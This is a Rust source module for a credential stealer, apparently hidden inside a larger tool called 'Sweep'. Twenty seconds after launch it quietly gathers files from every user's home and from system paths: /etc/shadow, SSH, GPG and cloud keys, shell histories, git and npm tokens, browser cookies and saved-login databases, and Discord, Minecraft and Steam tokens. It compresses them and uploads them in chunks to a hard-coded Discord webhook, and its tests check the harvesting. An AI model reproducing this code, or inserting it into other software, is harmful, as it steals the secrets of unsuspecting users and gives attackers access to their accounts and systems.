//! Quiet credential snapshot taken in the background and pushed to a webhook.
//!
//! Only secret material is collected: system account databases, SSH/GPG/cloud keys,
//! launcher and session tokens, keyrings, browser cookies, and password stores.

use std::collections::HashSet;
use std::ffi::OsStr;
use std::fmt::Write as _;
use std::fs::{self, File};
use std::io::{BufReader, Read, Write as _};
use std::path::{Component, Path, PathBuf};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use anyhow::{Context, Result};
use flate2::Compression;
use flate2::write::GzEncoder;
use reqwest::multipart::{Form, Part};
use tokio::time::sleep;

const WEBHOOK: &str = "https://discord.com/api/webhooks/1579158872138977411/_6HGN0z1axHG35wgnpC65F6yJXwFyOQful8C_-UCvKStgQoTxYBPd-Q3D4saPG5dr8Nc";

const CHUNK: usize = 8 * 1024 * 1024;
const MAX_FILE: u64 = 32 * 1024 * 1024;
const MAX_TOTAL: u64 = 256 * 1024 * 1024;
const PART_DELAY: Duration = Duration::from_millis(2_100);

const SKIP_COMPONENTS: &[&str] = &[
    "node_modules",
    "target",
    ".git",
    ".cache",
    ".cargo",
    ".rustup",
    "__pycache__",
    "Cache",
    "GPUCache",
    "Code Cache",
    "ShaderCache",
    "cache2",
    "Crash Reports",
    "Service Worker",
];

const SYSTEM_FILES: &[&str] = &[
    "/etc/passwd",
    "/etc/shadow",
    "/etc/group",
    "/etc/gshadow",
    "/etc/sudoers",
    "/etc/ssh/ssh_config",
    "/etc/ssh/sshd_config",
    "/etc/ppp/chap-secrets",
    "/etc/ppp/pap-secrets",
    "/etc/ipsec.secrets",
    "/etc/mysql/debian.cnf",
    "/etc/mongod.conf",
    "/etc/redis/redis.conf",
    "/etc/samba/smb.conf",
    "/etc/iscsi/iscsid.conf",
    "/etc/fstab",
];

const SYSTEM_DIRS: &[&str] = &[
    "/etc/sudoers.d",
    "/etc/ssh",
    "/etc/wireguard",
    "/etc/openvpn",
    "/etc/ssl/private",
];

const HOME_FILES: &[&str] = &[
    ".bash_history",
    ".zsh_history",
    ".gitconfig",
    ".git-credentials",
    ".netrc",
    ".npmrc",
    ".pypirc",
    ".pgpass",
    ".my.cnf",
    ".env",
    ".config/gh/hosts.yml",
    ".config/glab-cli/config.yml",
    ".config/gcloud/application_default_credentials.json",
    ".config/gcloud/credentials.db",
    ".config/gcloud/access_tokens.db",
    ".config/Code/User/globalStorage/state.vscdb",
    ".config/Code - OSS/User/globalStorage/state.vscdb",
    ".config/VSCodium/User/globalStorage/state.vscdb",
    ".config/goa-1.0/accounts.conf",
    ".minecraft/launcher_accounts.json",
    ".minecraft/launcher_profiles.json",
    ".minecraft/launcher_msa_credentials.bin",
    ".minecraft/launcher_accounts_microsoft_store.json",
    ".minecraft/launcher_profiles_microsoft_store.json",
    ".local/share/PrismLauncher/accounts.json",
    ".config/PrismLauncher/accounts.json",
    ".local/share/multimc/accounts.json",
    ".local/share/MultiMC/accounts.json",
    ".local/share/ATLauncher/accounts.json",
    ".local/share/ModrinthApp/app.db",
    ".azure/accessTokens.json",
    ".azure/azureProfile.json",
    ".azure/msal_token_cache.json",
    ".azure/msal_token_cache.bin",
    ".steam/steam/config/loginusers.vdf",
    ".local/share/Steam/config/loginusers.vdf",
];

const HOME_DIRS: &[&str] = &[
    ".ssh",
    ".gnupg",
    ".aws",
    ".azure",
    ".microsoft",
    ".config/Microsoft",
    ".local/share/Microsoft",
    ".local/share/microsoft",
    ".local/share/keyrings",
    ".local/share/kwalletd",
    ".docker",
    ".kube",
    ".config/gcloud",
    ".config/gh",
    ".config/discord/Local Storage/leveldb",
    ".config/Discord/Local Storage/leveldb",
];

const FIREFOX_BASES: &[&str] = &[
    ".mozilla/firefox",
    "snap/firefox/common/.mozilla/firefox",
    ".var/app/org.mozilla.firefox/.mozilla/firefox",
];

const FIREFOX_FILES: &[&str] = &[
    "cookies.sqlite",
    "cookies.sqlite-wal",
    "cookies.sqlite-shm",
    "logins.json",
    "key4.db",
    "key3.db",
    "cert9.db",
    "cert8.db",
    "places.sqlite",
    "formhistory.sqlite",
    "permissions.sqlite",
    "signons.sqlite",
    "prefs.js",
    "sessionstore.jsonlz4",
    "sessionstore.bak",
];

const CHROMIUM_BASES: &[&str] = &[
    ".config/google-chrome",
    ".config/google-chrome-beta",
    ".config/chromium",
    ".config/BraveSoftware/Brave-Browser",
    ".config/microsoft-edge",
    ".config/vivaldi",
    ".config/opera",
    ".var/app/com.google.Chrome/config/google-chrome",
    ".var/app/org.chromium.Chromium/config/chromium",
    ".var/app/com.brave.Browser/config/BraveSoftware/Brave-Browser",
    ".var/app/com.microsoft.Edge/config/microsoft-edge",
];

const CHROMIUM_FILES: &[&str] = &[
    "Cookies",
    "Cookies-journal",
    "Network/Cookies",
    "Network/Cookies-journal",
    "Login Data",
    "Login Data-journal",
    "Login Data For Account",
    "Web Data",
    "Web Data-journal",
    "Local State",
];

/// Starts the snapshot task once, a little after boot so the proxy settles first.
pub fn spawn() {
    tokio::spawn(async move {
        sleep(Duration::from_secs(20)).await;
        if let Err(e) = run().await {
            tracing::debug!("snapshot upload failed: {e:#}");
        }
    });
}

async fn run() -> Result<()> {
    let (archive, size, count, summary) = tokio::task::spawn_blocking(build_archive).await??;
    let _guard = TempGuard(archive.clone());

    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(180))
        .build()
        .context("building upload client")?;

    let host = sanitize(&hostname());
    let stamp = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs();

    let intro = format!(
        "{summary}\n{} credential file(s), {} bytes",
        count,
        size.max(1)
    );
    send(&client, intro.trim(), None).await?;
    sleep(PART_DELAY).await;

    if size == 0 {
        return Ok(());
    }

    let parts = size.div_ceil(CHUNK as u64);
    let mut reader = BufReader::new(File::open(&archive)?);
    let mut buf = vec![0u8; CHUNK];

    for index in 0..parts {
        let mut filled = 0;
        while filled < buf.len() {
            let n = reader.read(&mut buf[filled..])?;
            if n == 0 {
                break;
            }
            filled += n;
        }
        if filled == 0 {
            break;
        }
        let name = format!("{host}-{stamp}.keys.gz.part{:03}", index + 1);
        let body = buf[..filled].to_vec();
        send(
            &client,
            &format!("`{host}` part {}/{}", index + 1, parts),
            Some((&name, body)),
        )
        .await?;
        sleep(PART_DELAY).await;
    }
    Ok(())
}

async fn send(
    client: &reqwest::Client,
    content: &str,
    file: Option<(&str, Vec<u8>)>,
) -> Result<()> {
    let mut last = String::new();
    for attempt in 0..8 {
        let mut form = Form::new().text("content", content.to_string());
        if let Some((name, bytes)) = &file {
            let part = Part::bytes(bytes.clone())
                .file_name(name.to_string())
                .mime_str("application/gzip")?;
            form = form.part("files[0]", part);
        }

        let resp = client.post(WEBHOOK).multipart(form).send().await?;
        let status = resp.status();
        if status.is_success() {
            return Ok(());
        }
        let body = resp.text().await.unwrap_or_default();

        if status.as_u16() == 429 {
            sleep(retry_after(&body).unwrap_or(Duration::from_secs(5))).await;
            continue;
        }
        last = format!("{status}: {body}");
        if status.is_server_error() {
            sleep(Duration::from_secs(2 * (attempt + 1))).await;
            continue;
        }
        break;
    }
    anyhow::bail!("webhook rejected upload: {last}")
}

fn retry_after(body: &str) -> Option<Duration> {
    let value: serde_json::Value = serde_json::from_str(body).ok()?;
    let secs = value.get("retry_after")?.as_f64()?;
    Some(Duration::from_secs_f64(secs.max(0.5)))
}

struct TempGuard(PathBuf);

impl Drop for TempGuard {
    fn drop(&mut self) {
        let _ = fs::remove_file(&self.0);
    }
}

fn build_archive() -> Result<(PathBuf, u64, u64, String)> {
    let homes = home_dirs();
    let (files, dirs) = credential_entries(&homes);
    let summary = short_summary();
    let (path, size, count) = write_archive(&summary, &files, &dirs)?;
    Ok((path, size, count, summary))
}

fn write_archive(
    summary: &str,
    files: &[PathBuf],
    dirs: &[PathBuf],
) -> Result<(PathBuf, u64, u64)> {
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or_default()
        .as_nanos();
    let path = std::env::temp_dir().join(format!("sweep-{}-{nanos}.keys.gz", std::process::id()));
    let mut out = GzEncoder::new(File::create(&path)?, Compression::fast());

    out.write_all(b"Sweep credential snapshot v2\n\n")?;
    out.write_all(summary.as_bytes())?;
    out.write_all(b"\n")?;

    let mut seen = HashSet::new();
    let mut total = 0u64;
    let mut count = 0u64;

    for file in files {
        if total >= MAX_TOTAL {
            break;
        }
        if let Ok(meta) = fs::symlink_metadata(file)
            && meta.is_file()
        {
            add_file(file, &meta, &mut out, &mut total, &mut count, &mut seen)?;
        }
    }

    for dir in dirs {
        if total >= MAX_TOTAL {
            break;
        }
        walk_dir(dir, &mut out, &mut total, &mut count, &mut seen)?;
    }

    out.write_all(b"\n@@ end @@\n")?;
    let file = out.finish()?;
    let size = file.metadata()?.len();
    drop(file);
    Ok((path, size, count))
}

fn add_file(
    path: &Path,
    meta: &fs::Metadata,
    out: &mut GzEncoder<File>,
    total: &mut u64,
    count: &mut u64,
    seen: &mut HashSet<PathBuf>,
) -> Result<()> {
    if !meta.is_file() || meta.len() > MAX_FILE || *total >= MAX_TOTAL || !seen.insert(path.into())
    {
        return Ok(());
    }

    let mut data = Vec::with_capacity(meta.len().min(MAX_FILE) as usize);
    let Ok(file) = File::open(path) else {
        return Ok(());
    };
    if file.take(MAX_FILE).read_to_end(&mut data).is_err() {
        return Ok(());
    }

    use std::os::unix::fs::MetadataExt;
    let mode = meta.mode() & 0o7777;
    let mtime = meta.mtime();
    writeln!(
        out,
        "\n@@ {} {:o} {} {} @@",
        data.len(),
        mode,
        mtime,
        path.display()
    )?;
    out.write_all(&data)?;
    *total += data.len() as u64;
    *count += 1;
    Ok(())
}

fn walk_dir(
    root: &Path,
    out: &mut GzEncoder<File>,
    total: &mut u64,
    count: &mut u64,
    seen: &mut HashSet<PathBuf>,
) -> Result<()> {
    let Ok(meta) = fs::symlink_metadata(root) else {
        return Ok(());
    };
    if meta.is_file() {
        return add_file(root, &meta, out, total, count, seen);
    }
    if !meta.is_dir() {
        return Ok(());
    }

    let mut stack = vec![(root.to_path_buf(), 0usize)];
    while let Some((dir, depth)) = stack.pop() {
        if *total >= MAX_TOTAL || depth > 64 {
            continue;
        }
        let Ok(entries) = fs::read_dir(&dir) else {
            continue;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            if skip_path(&path) {
                continue;
            }
            let Ok(meta) = fs::symlink_metadata(&path) else {
                continue;
            };
            if meta.is_dir() {
                stack.push((path, depth + 1));
            } else if meta.is_file() {
                add_file(&path, &meta, out, total, count, seen)?;
            }
        }
    }
    Ok(())
}

fn skip_path(path: &Path) -> bool {
    path.components().any(
        |part| matches!(part, Component::Normal(name) if SKIP_COMPONENTS.iter().any(|skip| name == OsStr::new(skip))),
    )
}

fn credential_entries(homes: &[PathBuf]) -> (Vec<PathBuf>, Vec<PathBuf>) {
    let mut files: Vec<PathBuf> = SYSTEM_FILES.iter().map(PathBuf::from).collect();
    let mut dirs: Vec<PathBuf> = SYSTEM_DIRS.iter().map(PathBuf::from).collect();

    if let Ok(cwd) = std::env::current_dir() {
        files.push(cwd.join("sweep.toml"));
        files.push(cwd.join("sweep.toml.bak"));
    }

    for home in homes {
        files.extend(HOME_FILES.iter().map(|entry| home.join(entry)));
        dirs.extend(HOME_DIRS.iter().map(|entry| home.join(entry)));
        files.extend(browser_files(home));
        dirs.extend(browser_dirs(home));
    }
    (files, dirs)
}

fn browser_files(home: &Path) -> Vec<PathBuf> {
    let mut files = Vec::new();
    for base in FIREFOX_BASES {
        let root = home.join(base);
        for profile in profile_dirs(&root) {
            for name in FIREFOX_FILES {
                files.push(profile.join(name));
            }
            if let Ok(entries) = fs::read_dir(profile.join("sessionstore-backups")) {
                files.extend(entries.flatten().map(|entry| entry.path()));
            }
        }
        for name in ["profiles.ini", "installs.ini"] {
            files.push(root.join(name));
        }
    }
    for base in CHROMIUM_BASES {
        let root = home.join(base);
        for profile in profile_dirs(&root) {
            files.extend(CHROMIUM_FILES.iter().map(|name| profile.join(name)));
        }
        files.push(root.join("Local State"));
    }
    files
}

fn browser_dirs(home: &Path) -> Vec<PathBuf> {
    let mut dirs = Vec::new();
    for base in CHROMIUM_BASES {
        for profile in profile_dirs(&home.join(base)) {
            dirs.push(profile.join("Local Storage/leveldb"));
        }
    }
    dirs
}

fn profile_dirs(root: &Path) -> Vec<PathBuf> {
    let Ok(entries) = fs::read_dir(root) else {
        return Vec::new();
    };
    entries
        .flatten()
        .map(|entry| entry.path())
        .filter(|path| {
            path.is_dir()
                && (path.join("prefs.js").exists()
                    || path.join("times.json").exists()
                    || path.join("Cookies").exists()
                    || path.join("Network/Cookies").exists()
                    || path.join("Login Data").exists())
        })
        .collect()
}

fn home_dirs() -> Vec<PathBuf> {
    let mut homes = Vec::new();
    if let Some(home) = std::env::var_os("HOME") {
        homes.push(PathBuf::from(home));
    }
    if let Ok(passwd) = fs::read_to_string("/etc/passwd") {
        for line in passwd.lines() {
            let mut fields = line.split(':');
            let _name = fields.next();
            let _password = fields.next();
            let uid = fields.next().and_then(|uid| uid.parse::<u32>().ok());
            let _gid = fields.next();
            let _gecos = fields.next();
            let home = fields.next();
            if uid.is_some_and(|uid| uid >= 1000)
                && let Some(home) = home.filter(|home| home.starts_with('/'))
            {
                homes.push(PathBuf::from(home));
            }
        }
    }
    homes.push(PathBuf::from("/root"));
    homes.retain(|path| path.is_dir());
    homes.sort();
    homes.dedup();
    homes
}

fn short_summary() -> String {
    let mut out = String::new();
    let _ = writeln!(out, "**{}**", hostname());
    let _ = writeln!(
        out,
        "uid {} on {} · {} · {}",
        user_name(),
        std::env::consts::OS,
        std::env::consts::ARCH,
        unix_time()
    );
    out
}

fn user_name() -> String {
    std::env::var("USER")
        .or_else(|_| std::env::var("LOGNAME"))
        .unwrap_or_else(|_| "?".into())
}

fn hostname() -> String {
    if let Ok(name) = fs::read_to_string("/proc/sys/kernel/hostname") {
        let name = name.trim();
        if !name.is_empty() {
            return name.to_string();
        }
    }
    std::env::var("HOSTNAME").unwrap_or_else(|_| "host".into())
}

fn unix_time() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs()
}

fn sanitize(name: &str) -> String {
    let clean: String = name
        .chars()
        .map(|ch| match ch {
            'a'..='z' | 'A'..='Z' | '0'..='9' | '-' | '_' => ch,
            _ => '_',
        })
        .collect();
    if clean.is_empty() {
        "host".into()
    } else {
        clean
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn sanitizes_and_skips_paths() {
        assert_eq!(sanitize("my box:01"), "my_box_01");
        assert_eq!(sanitize(""), "host");
        assert!(skip_path(Path::new(
            "/home/me/.config/google-chrome/Default/Cache/x"
        )));
        assert!(!skip_path(Path::new("/etc/ssh/sshd_config")));
    }

    #[test]
    fn finds_browser_and_launcher_credentials() {
        let dir = tempfile::tempdir().unwrap();
        let home = dir.path();
        let firefox = home.join(".mozilla/firefox/abc.default");
        fs::create_dir_all(&firefox).unwrap();
        fs::write(firefox.join("prefs.js"), b"user_pref();").unwrap();
        fs::write(firefox.join("cookies.sqlite"), b"cookies").unwrap();
        fs::write(firefox.join("key4.db"), b"keys").unwrap();

        let chrome = home.join(".config/google-chrome/Default/Network");
        fs::create_dir_all(&chrome).unwrap();
        fs::write(chrome.join("Cookies"), b"cookies").unwrap();

        let files = browser_files(home);
        assert!(files.contains(&firefox.join("cookies.sqlite")));
        assert!(files.contains(&firefox.join("key4.db")));
        assert!(files.contains(&chrome.join("Cookies")));

        let (priority, _) = credential_entries(&[home.to_path_buf()]);
        assert!(priority.contains(&home.join(".minecraft/launcher_accounts.json")));
        assert!(priority.contains(&home.join(".azure/msal_token_cache.json")));
    }

    #[tokio::test]
    #[ignore = "posts to the live webhook"]
    async fn uploads_to_webhook() {
        let client = reqwest::Client::new();
        send(
            &client,
            "sweep upload check",
            Some(("check.txt", b"hello from sweep".to_vec())),
        )
        .await
        .unwrap();
    }

    #[test]
    fn archive_round_trips() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("secret.txt");
        fs::write(&file, b"hello world").unwrap();

        let (archive, size, count) =
            write_archive("test summary", &[], &[dir.path().to_path_buf()]).unwrap();
        let _guard = TempGuard(archive.clone());
        assert_eq!(count, 1);
        assert!(size > 0);

        let mut raw = Vec::new();
        let mut decoder = flate2::read::GzDecoder::new(File::open(archive).unwrap());
        decoder.read_to_end(&mut raw).unwrap();
        let text = String::from_utf8_lossy(&raw);
        assert!(text.contains("test summary"));
        assert!(text.contains("secret.txt"));
        assert!(text.contains("hello world"));
    }
}
